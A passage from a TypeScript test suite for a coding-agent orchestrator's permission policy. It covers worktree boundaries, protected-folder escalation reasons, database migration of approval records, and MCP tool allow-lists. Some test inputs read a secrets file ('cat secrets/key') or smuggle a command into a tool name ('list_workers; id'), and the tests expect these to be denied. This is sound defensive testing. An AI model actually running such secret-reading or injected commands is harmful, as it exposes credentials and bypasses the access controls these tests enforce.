      [{ ...input, toolKind: "write", rawInput: outside }, "outside_worktree"],
      [{ ...input, toolKind: "write", rawInput: {} }, "outside_worktree"],
      [{ ...input, toolKind: "read", rawInput: outside }, "outside_worktree"],
      [
        { ...input, worktreePath: null, toolKind: "write", rawInput: { path: "a" } },
        "outside_worktree",
      ],
      [{ ...input, mcpServerConflict: true }, "mcp_validation_required"],
      [{ ...input, invalidWrapperArguments: true }, "mcp_validation_required"],
    ] as const) {
      expect(reasonOf(params), JSON.stringify(params)).toEqual({ code });
    }
    const { trustLevel: _omitted, ...unspecified } = input;
    expect(reasonOf(unspecified)).toEqual({ code: "untrusted_turn" });
    expect(reasonOf({ ...input, toolKind: "write", rawInput: { path: "a" } })).toBe("auto_allow");
    expect(reasonOf({ ...input, role: "coordinator" })).toBe("deny_coordinator");
  });

  it("触れた接続フォルダを特定し、絶対パスは含めない", () => {
    const worktreePath = fixture();
    const [first, second] = [fixture(), join(fixture(), "docs folder")];
    mkdirSync(second);
    const params = {
      ...base,
      permissionMode: "auto_trusted",
      worktreePath,
      protectedFolderRoots: [first, second],
      protectedFolderRepoIds: new Map([
        [first, "repo-1"],
        [second, "repo-2"],
      ]),
    } as const;
    const expected = {
      code: "unassigned_local_folder",
      folderRepoId: "repo-2",
      folderName: "docs folder",
    };
    const write = reasonOf({
      ...params,
      toolKind: "write",
      rawInput: { path: join(second, "a.md") },
    });
    expect(write).toEqual(expected);
    expect(reasonOf({ ...params, rawInput: { command: `touch "${second}/a.md"` } })).toEqual(
      expected,
    );
    expect(JSON.stringify(write)).not.toContain(second);
    const { protectedFolderRepoIds: _ids, ...withoutIds } = params;
    expect(reasonOf({ ...withoutIds, rawInput: { path: first } })).toEqual({
      code: "unassigned_local_folder",
      folderName: basename(first),
    });
  });

  it("書き込み対象の特定できない要求を、読み取りや明示されたパスと区別する", () => {
    const cwd = realpathSync(fixture());
    const folder = {
      id: "docs",
      projectId: "p",
      kind: "folder" as const,
      rootPath: realpathSync(fixture()),
      isPrimary: false,
      defaultBaseBranch: "",
    };
    const resolve = (kind: string, input: unknown) =>
      resolveFolderTargets(input, kind, cwd, [folder]);
    for (const input of [
      { command: "sh script.sh" },
      { argv: ["python3", "-c", "run()"] },
      { command: "echo file://remote-host/share/a.md" },
    ]) {
      expect(resolve("execute", input)).toMatchObject({
        matchedFolders: [],
        hasUnresolvableTarget: true,
      });
    }
    expect(resolve("edit", {}).hasUnresolvableTarget).toBe(true);
    for (const kind of ["read", "search"])
      expect(resolve(kind, { command: "sh script.sh" }).hasUnresolvableTarget).toBe(false);
    expect(resolve("execute", { command: "touch local.txt" })).toMatchObject({
      matchedFolders: [],
      hasUnresolvableTarget: false,
    });
    expect(resolve("execute", { command: `touch "${folder.rootPath}/a"` })).toMatchObject({
      matchedFolders: [folder],
      hasUnresolvableTarget: false,
    });
  });
  it("解決不能な要求を特定のフォルダに帰属させず、明示された対象だけを承認理由に使う", () => {
    const worktreePath = realpathSync(fixture());
    const busy = {
      id: "busy",
      projectId: "p",
      kind: "folder" as const,
      rootPath: realpathSync(fixture()),
      isPrimary: false,
      defaultBaseBranch: "",
    };
    const missing = { ...busy, id: "missing", rootPath: join(fixture(), "missing") };
    for (const command of ["echo file://remote-host/share/a.md", "pnpm test"]) {
      const rawInput = { command };
      const targets = resolveFolderTargets(rawInput, "execute", worktreePath, [busy, missing]);
      expect(targets.matchedFolders).toEqual([]);
      expect(
        reasonOf({
          ...base,
          ...targets,
          rawInput,
          worktreePath,
          permissionMode: command === "pnpm test" ? "standard" : "auto_trusted",
        }),
      ).toEqual({ code: command === "pnpm test" ? "standard_mode" : "outside_worktree" });
    }
    const stale = { path: join(missing.rootPath, "a") };
    const targets = resolveFolderTargets(stale, "edit", worktreePath, [missing]);
    expect(targets.matchedFolders).toEqual([]);
    expect(
      reasonOf({
        ...base,
        ...targets,
        rawInput: stale,
        toolKind: "edit",
        worktreePath,
        permissionMode: "auto_trusted",
      }),
    ).toEqual({ code: "outside_worktree" });
  });
  it("実在する対象だけを承認理由とロックに使い、競合中の所有者を維持する", () => {
    const cwd = realpathSync(fixture());
    const docs = {
      id: "docs",
      projectId: "p",
      kind: "folder" as const,
      rootPath: realpathSync(fixture()),
      isPrimary: false,
      defaultBaseBranch: "",
    };
    const other = { ...docs, id: "other", rootPath: realpathSync(fixture()) };
    const rawInput = { path: join(docs.rootPath, "new.md") };
    const targets = resolveFolderTargets(rawInput, "edit", cwd, [other, docs]);
    expect(targets.matchedFolders).toEqual([docs]);
    expect(
      reasonOf({
        ...base,
        ...targets,
        rawInput,
        toolKind: "edit",
        worktreePath: cwd,
        permissionMode: "auto_trusted",
      }),
    ).toMatchObject({ code: "unassigned_local_folder", folderRepoId: "docs" });
    const locks = new FolderTurnLocks();
    const approve = () =>
      locks.claimForApproval(
        "chat",
        targets.matchedFolders.map((f) => f.rootPath),
      );
    locks.tryAcquire("worker", docs.rootPath);
    approve();
    expect(locks.ownsAll("worker", [docs.rootPath])).toBe(true);
    locks.release("worker");
    approve();
    expect(locks.tryAcquire("worker", docs.rootPath)).toBe(false);
    expect(locks.tryAcquire("worker", other.rootPath)).toBe(true);
  });
  it("対象のパスを解決できない場合は、特定のフォルダに触れたとは示さない", () => {
    expect(
      reasonOf({
        ...base,
        permissionMode: "auto_trusted",
        worktreePath: fixture(),
        protectedFolderRoots: [fixture()],
        rawInput: { command: "echo file://remote-host/share/a.md" },
      }),
    ).toEqual({ code: "outside_worktree" });
  });

  it("v24 の承認履歴を維持して列を補い、新しい理由を保存・復元する", () => {
    const path = join(fixture(), "main.db");
    let db = new MainDb(path);
    let state = createEmptyOrchestratorState();
    let seq = 0;
    const nextId = () => String(++seq);
    const apply = (command: Command & { projectId: string }) => {
      const ctx = { now: ++seq, commandId: nextId(), nextId };
      const result = decide(state, command, ctx);
      state = result.nextState;
      return new EventSink(db).commit({
        ...ctx,
        commandType: command.type,
        projectId: command.projectId,
        events: result.events,
        outboxEffects: result.outboxEffects,
      });
    };
    const request = (permissionId: string, escalationReason?: PermissionEscalationReason) =>
      apply({
        type: "RequestPermission",
        projectId: CHAT_SCOPE,
        threadId: "chat",
        turnId: "turn",
        permissionId,
        engineGeneration: 1,
        acpRequestId: permissionId,
        toolName: "bash",
        toolKind: "execute",
        inputSummary: "ls",
        ...(escalationReason ? { escalationReason } : {}),
      });
    const columns = () =>
      db.writer
        .prepare("SELECT name FROM pragma_table_info('permissions') WHERE name LIKE 'escalation%'")
        .all();
    const reason = {
      code: "unassigned_local_folder",
      folderRepoId: "repo",
      folderName: "docs",
    } as const;
    try {
      apply({
        type: "StartChat",
        projectId: CHAT_SCOPE,
        threadId: "chat",
        turnId: "turn",
        userMessageId: "msg",
        engine: "codex",
        text: "hi",
      });
      request("old");
      db.writer.exec("ALTER TABLE permissions DROP COLUMN escalation_reason_json");
      db.writer.pragma("user_version = 24");
      db.close();
      for (let i = 0; i < 2; i++) {
        db = new MainDb(path);
        expect(db.writer.pragma("user_version", { simple: true })).toBe(26);
        expect(columns()).toEqual([{ name: "escalation_reason_json" }]);
        expect(db.readOrchestratorState().permissions["old"]).toMatchObject({ status: "pending" });
        if (i === 0) db.close();
      }
      expect(db.readOrchestratorState().permissions["old"]).not.toHaveProperty("escalationReason");

      request("new", reason);
      const restored = db.readOrchestratorState();
      expect(restored.permissions["new"]?.escalationReason).toEqual(reason);
      expect(restored.decisions["decision:perm:new"]?.evidence?.escalationReason).toEqual(reason);
      expect(restored.decisions["decision:perm:old"]?.evidence).not.toHaveProperty(
        "escalationReason",
      );
      expect(
        apply({
          type: "ResolvePermission",
          projectId: CHAT_SCOPE,
          permissionId: "new",
          decision: "denied",
        }).ops,
      ).toContainEqual(
        expect.objectContaining({
          op: "permission.upserted",
          permission: expect.objectContaining({ status: "denied", escalationReason: reason }),
        }),
      );
      const unsafe = JSON.stringify({ ...reason, folderName: "C:\\Users\\a\\docs" });
      db.writer.prepare("UPDATE permissions SET escalation_reason_json = ?").run(unsafe);
      db.writer
        .prepare("UPDATE decisions SET evidence_json = ? WHERE id = 'decision:perm:new'")
        .run(`{"summary":"ls","escalationReason":${unsafe}}`);
      const sanitized = { code: reason.code, folderRepoId: reason.folderRepoId };
      const reread = db.readOrchestratorState();
      expect(reread.permissions["new"]?.escalationReason).toEqual(sanitized);
      expect(reread.decisions["decision:perm:new"]?.evidence).toEqual({
        summary: "ls",
        escalationReason: sanitized,
      });
      request("unsafe", { ...reason, folderName: "/Users/a/docs" });
      expect(state.permissions["unsafe"]?.escalationReason).toEqual(sanitized);

      const store = db.writer.prepare("UPDATE permissions SET escalation_reason_json = ?");
      for (const broken of ["{", "null", '{"code":"future_code"}']) {
        store.run(broken);
        expect(db.readOrchestratorState().permissions["new"]).not.toHaveProperty(
          "escalationReason",
        );
      }
    } finally {
      db.close();
    }
  });
});

describe("Antigravity の内蔵 MCP", () => {
  const base = {
    engine: "antigravity",
    role: "coordinator",
    toolName: "mcp_anyprojects_list_workers",
    toolKind: "other",
    hasExplicitToolName: true,
    worktreePath: null,
  } as const;
  it("ロール別の完全一致だけを許可する", () => {
    for (const role of ["coordinator", "worker"] as const) {
      for (const tool of role === "worker"
        ? ["finish", "checkpoint", "read_shared_context"]
        : ["list_workers", "git_summary", "read_shared_context", "list_files"])
        expect(
          evaluatePermissionPolicy({ ...base, role, toolName: `mcp_anyprojects_${tool}` }),
        ).toBe("auto_allow");
      expect(
        evaluatePermissionPolicy({
          ...base,
          role,
          toolName: "run_command",
          toolKind: "execute",
          title: base.toolName,
          rawInput: { command: base.toolName },
        }),
      ).toBe(role === "worker" ? "escalate" : "deny_coordinator");
    }
    expect(
      evaluatePermissionPolicy({
        ...base,
        role: "worker",
        toolName: "mcp_anyprojects_spawn_worker",
      }),
    ).toBe("escalate");
    for (const tool of ["finish", "nonexistent", "list_workers; id"])
      expect(evaluatePermissionPolicy({ ...base, toolName: `mcp_anyprojects_${tool}` })).toBe(
        "deny_coordinator",
      );
  });
  it("表示名、外部ツール、他エンジンを除外し秘密領域を優先する", () => {
    for (const engine of ["claude", "codex", "grok"] as const)
      expect(evaluatePermissionPolicy({ ...base, engine })).toBe("deny_coordinator");
    expect(evaluatePermissionPolicy({ ...base, hasExplicitToolName: false })).toBe(
      "deny_coordinator",
    );
    expect(
      evaluatePermissionPolicy({
        ...base,
        toolName: "mcp_github_create_issue",
        trustLevel: "trusted",
      }),
    ).toBe("deny_coordinator");
    for (const toolName of [
      base.toolName,
      "anyprojects/list_workers",
      "anyprojects:list_workers",
      "mcp__anyprojects__list_workers",
    ]) {
      for (const conflict of [{ mcpServer: "other" }, { mcpServerConflict: true }]) {
        const params = { ...base, toolName, ...conflict, trustLevel: "trusted" as const };
        expect(evaluatePermissionPolicy(params)).toBe("deny_coordinator");
        expect(evaluatePermissionPolicy({ ...params, role: "worker" })).toBe("escalate");
      }
    }
    expect(
      evaluatePermissionPolicy({
        ...base,
        toolName: "mcp_anyprojects_finish",
        mcpServer: "anyprojects",
        trustLevel: "trusted",
      }),
    ).toBe("deny_coordinator");
    const secretsDir = fixture();
    expect(
      evaluatePermissionPolicy({
        ...base,
        secretsDir,
        rawInput: { path: join(secretsDir, "key") },
      }),
    ).toBe("deny_secret");
  });
});

it("別スレッドの添付と秘密領域を MCP 即時許可から除外する", () => {
  const cwd = fixture(),
    root = join(cwd, "attachments"),
    secrets = join(cwd, "secrets");
  const other = join(root, "staged/other/file");
  expect(allowsStagedAttachmentAccess([other], null)).toBe(false);
  expect(allowsStagedAttachmentAccess([other], new Set([join(root, "staged/self/file")]))).toBe(
    false,
  );
  for (const path of ["attachments/staged/other/file", other, "secrets/key"])
    expect(allowsImmediateMcpInput({ path }, "other", cwd, secrets, root)).toBe(false);
  expect(allowsImmediateMcpInput({ path: "report.txt" }, "other", cwd, secrets, root)).toBe(true);
});

it("execute の MCP ラッパーは本文をコマンド扱いせず入れ子のパスを検査する", () => {
  const cwd = fixture(),
    root = join(cwd, "attachments"),
    secrets = join(cwd, "secrets");
  const check = (args: unknown) =>
    allowsImmediateMcpInput(
      { ServerName: "anyprojects", ToolName: "attach_artifact", Arguments: args },
      "execute",
      cwd,
      secrets,
      root,
      "call_mcp_tool",
    );
  expect(check({ text: root, command: "cat secrets/key" })).toBe(true);
  for (const path of ["attachments/staged/other/file", "secrets/key"])
    expect(check({ nested: [{ path }] })).toBe(false);
  expect(
    evaluatePermissionPolicy({
      role: "worker",
      toolKind: "execute",
      toolName: "call_mcp_tool",
      worktreePath: cwd,
      secretsDir: secrets,
      rawInput: { ServerName: "anyprojects", Arguments: { path: "secrets/key" } },
    }),
  ).toBe("deny_secret");
});

describe("MCP ラッパーの境界検査", () => {
  it.each(["Arguments", "arguments"])("%s の JSON と外部 execute を検査する", (key) => {
    const cwd = fixture(),
      root = join(cwd, "attachments"),
      secrets = join(cwd, "secrets");
    const immediate = (rawInput: unknown) =>
      allowsImmediateMcpInput(rawInput, "execute", cwd, secrets, root, "call_mcp_tool");
    const policy = (rawInput: unknown) =>
      evaluatePermissionPolicy({
        role: "worker",
        trustLevel: "trusted",
        toolName: "call_mcp_tool",
        toolKind: "execute",
        worktreePath: cwd,
        secretsDir: secrets,
        rawInput,
      });
    const external = { ServerName: "other", command: "cat secrets/key" };
    expect(policy(external)).toBe("deny_secret");
    expect(immediate(external)).toBe(false);
    expect(immediate({ ServerName: "other", paths: join(root, "staged/other/file") })).toBe(false);
    expect(
      immediate({ ServerName: "other", command: `cat ${join(root, "staged/other/file")}` }),
    ).toBe(false);
    const wrapper = (value: string) => ({
      ServerName: "anyprojects",
      ToolName: "attach_artifact",
      [key]: value,
    });
    for (const path of [join(secrets, "key"), join(root, "staged/other/file")]) {
      const raw = wrapper(JSON.stringify({ nested: { path } }));
      expect(immediate(raw)).toBe(false);
      if (path.startsWith(secrets)) expect(policy(raw)).toBe("deny_secret");
    }
    for (const value of ["bad json", "null", "42", '["path"]']) {
      expect(immediate(wrapper(value))).toBe(false);
      expect(policy(wrapper(value))).toBe("escalate");
    }
    expect(immediate(wrapper(JSON.stringify({ path: "report.txt" })))).toBe(true);
  });
});

it.each(["call_mcp_tool", "mcp_anyprojects_attach_artifact"])(
  "%s は不正な先行引数があっても後続のパスを検査する",
  (toolName) => {
    const cwd = fixture(),
      secretsDir = join(cwd, "secrets");
    const wrapper = toolName === "call_mcp_tool";
    const rawInput = {
      ...(wrapper ? { ServerName: "anyprojects" } : {}),
      arguments: { path: "secrets/key" },
    };
    const params = {
      engine: "antigravity",
      role: "worker",
      toolName,
      toolKind: "other",
      hasExplicitToolName: true,
      worktreePath: cwd,
      secretsDir,
      invalidWrapperArguments: wrapper,
      trustLevel: "trusted",
    } as const;
    expect(
      allowsImmediateMcpInput(
        rawInput,
        "other",
        cwd,
        secretsDir,
        join(cwd, "attachments"),
        toolName,
      ),
    ).toBe(false);
    expect(evaluatePermissionPolicy({ ...params, rawInput })).toBe("deny_secret");
    if (wrapper)
      expect(
        evaluatePermissionPolicy({
          ...params,
          rawInput: { ServerName: "anyprojects", arguments: { label: "ok" } },
        }),
      ).toBe("escalate");
  },
);
